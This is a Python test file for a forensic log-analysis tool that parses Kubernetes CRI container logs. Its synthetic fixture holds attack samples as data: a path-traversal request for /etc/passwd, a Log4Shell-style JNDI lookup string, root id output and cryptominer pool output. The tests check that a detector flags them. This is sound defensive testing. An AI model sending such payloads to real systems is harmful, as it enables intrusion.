"""Kubernetes container logs (CRI format). Logs here are SYNTHETIC (made-up pods, addresses and output; miner and command output are the public shapes
such tools print, never run). A real-sample check runs when ARGUS_CRI_SAMPLE names plaso's test_data/cri.log (downloaded in CI with a pinned sha256,
never committed); it is compared with the count and values plaso's own test asserts."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine import rule_catalog as RC  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.cri_rules import artifact, run_cri  # noqa: E402
from argus_core.engine.parsers import cri as P  # noqa: E402
from argus_core.engine.results import Result, validate_result  # noqa: E402


def rec(t, msg, stream="stdout", flag="F"):
    return f"2026-03-03T{t}{'' if '+' in t else 'Z'} {stream} {flag} {msg}\n"


LOG = (rec("10:00:00.000000001", "2026/03/03 10:00:00 HTTP service listening on 0.0.0.0:80", "stderr")
       + rec("10:00:01.5", '10.0.2.1:1 - - [Tue, 03 Mar 2026 10:00:01 UTC] "GET /healthz HTTP/1.1" kube-probe/1.29')
       + rec("10:00:02.5", '203.0.113.9:2 - - [Tue, 03 Mar 2026 10:00:02 UTC] "GET /cgi-bin/../../etc/passwd?token=SeCrEtCri HTTP/1.1" curl/8')
       + rec("10:00:03.5", '203.0.113.9:3 - - [Tue, 03 Mar 2026 10:00:03 UTC] "GET /?x=${jndi:ldap://198.51.100.4/a} HTTP/1.1" -')
       + rec("10:00:04", "uid=0(root) gid=0(root) groups=0(root)")
       + rec("10:00:05", " * POOL #1      stratum+tcp://pool.example.net:3333 algo auto", flag="P")
       + rec("10:00:05.1", " (xmrig/6.21)")
       + rec("10:00:06+01:00", "sh: 1: wget: not found", "stderr"))


def run(text):
    k = P.parse(text)
    a = artifact(k)
    r = Result("ok", "t")
    run_cri(r, a, "ev", "0" * 64)
    return k, a, r


def findings(r):
    return sorted((i.data["rule"], i.severity) for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_detect(self):
        self.assertEqual(classify_head(LOG.encode()[:2048], len(LOG))["evidence_type"], "container_cri_log")
        self.assertIsNone(P.detect(b"2026-03-03T10:00:00Z something else entirely\n2026-03-03T10:00:01Z more\n"))
        self.assertIsNone(P.detect(b"2026-03-03 10:00:00 stdout F not rfc3339\n2026-03-03 10:00:01 stdout F x\n"))

    def test_fields(self):
        k, a, _r = run(LOG)
        self.assertEqual((len(k["records"]), len(k["messages"]), k["unmatched_lines"]), (8, 7, 0))
        self.assertEqual(k["records"][0]["time"], "2026-03-03T10:00:00.000000Z")
        self.assertEqual(k["records"][-1]["time"], "2026-03-03T09:00:06.000000Z")              # offset converted to UTC
        joined = [m for m in k["messages"] if m["line"] == 6][0]
        self.assertEqual(joined["message"], " * POOL #1      stratum+tcp://pool.example.net:3333 algo auto (xmrig/6.21)")   # P + F joined
        self.assertEqual(a["digest"]["partial_records"], 1)

    def test_rules(self):
        _k, a, r = run(LOG)
        self.assertEqual(findings(r), [("cri_command_output", "medium"), ("cri_command_output", "medium"), ("cri_cryptominer_output", "high"),
                                       ("cri_web_jndi_lookup", "high"), ("cri_web_path_traversal", "medium")])
        self.assertEqual(sorted((i.data["rule"], i.basis[0].locator) for i in r.items if i.kind == "finding" and i.data["rule"].startswith("cri_web")),
                         [("cri_web_jndi_lookup", "line 4"), ("cri_web_path_traversal", "line 3")])
        self.assertEqual(sorted(e.kind for e in r.timeline), ["container.command_output", "container.command_output", "container.miner_output",
                                                             "container.web_attack", "container.web_attack"])
        self.assertTrue(all(RC.lookup(i.data["rule"]) for i in r.items if i.kind == "finding"))
        self.assertNotIn("SeCrEtCri", repr(a) + repr([i.title for i in r.items]))
        validate_result(r, allowed_evidence=frozenset({"ev"}))

    def test_ordinary_is_quiet(self):
        text = "".join(rec(f"10:00:{i:02d}", f'10.0.2.1:{i} - - [x] "GET /readiness HTTP/1.1" kube-probe/1.29') for i in range(40))
        _k, _a, r = run(text + rec("10:01:00", "Health service listening on 0.0.0.0:81", "stderr"))
        self.assertEqual(findings(r), [])

    def test_unfinished_and_bounds(self):
        _k, a, r = run(rec("10:00:00", "a" * 100, flag="P"))
        self.assertEqual(a["digest"]["unfinished"], 1)
        self.assertTrue(any("partial (P) record" in w for w in r.warnings))
        big = "".join(rec("10:00:00", "uid=0(root) gid=0(root)") for _ in range(500))
        _k, a, r = run(big)
        self.assertLessEqual(len(a["entries"]), 300)
        self.assertLessEqual(len(a["digest"]["command_output"]), 50)
        huge = rec("10:00:00", "x" * 9000, flag="P") * 10 + rec("10:00:01", "end")
        k, _a, _r = run(huge)
        self.assertLessEqual(len(k["messages"][0]["message"]), P.MAX_MSG)


class LongValues(unittest.TestCase):
    def test_long_messages_give_a_valid_result(self):
        text = (rec("10:00:00", '1.2.3.4 - - [x] "GET /' + "a" * 3000 + "/../../etc/passwd HTTP/1.1\" curl")
                + rec("10:00:01", "stratum+tcp://pool.example.net:3333 " + "y" * 5000) + rec("10:00:02", "uid=0(root) gid=0(root) " + "z" * 5000))
        _k, _a, r = run(text)
        self.assertTrue(all(len(i.title) <= 300 for i in r.items))
        self.assertEqual(len([i for i in r.items if i.kind == "finding"]), 3)
        validate_result(r, allowed_evidence=frozenset({"ev"}))


class Reference(unittest.TestCase):
    def test_plaso_sample(self):
        p = os.environ.get("ARGUS_CRI_SAMPLE")
        if not p:
            self.skipTest("ARGUS_CRI_SAMPLE not set")
        data = Path(p).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), "c85169cd3e84c8e40825c53e6a03be23f81e61535a01d185e8628679489c470d")
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "container_cri_log")
        k = P.parse(data.decode("utf-8"))
        self.assertEqual((len(k["records"]), k["unmatched_lines"]), (17, 0))                     # plaso: 17 event_data, no warnings
        r0 = k["records"][0]
        self.assertEqual((r0["flag"], r0["message"], r0["stream"], r0["time"]), ("P", "log content 1", "stdout", "2016-10-06T00:17:09.669794Z"))   # plaso event 0
        _k, _a, r = run(data.decode("utf-8"))
        self.assertEqual(findings(r), [])                                                        # probes and a browser request: nothing matches
        validate_result(r, allowed_evidence=frozenset({"ev"}))


if __name__ == "__main__":
    unittest.main()
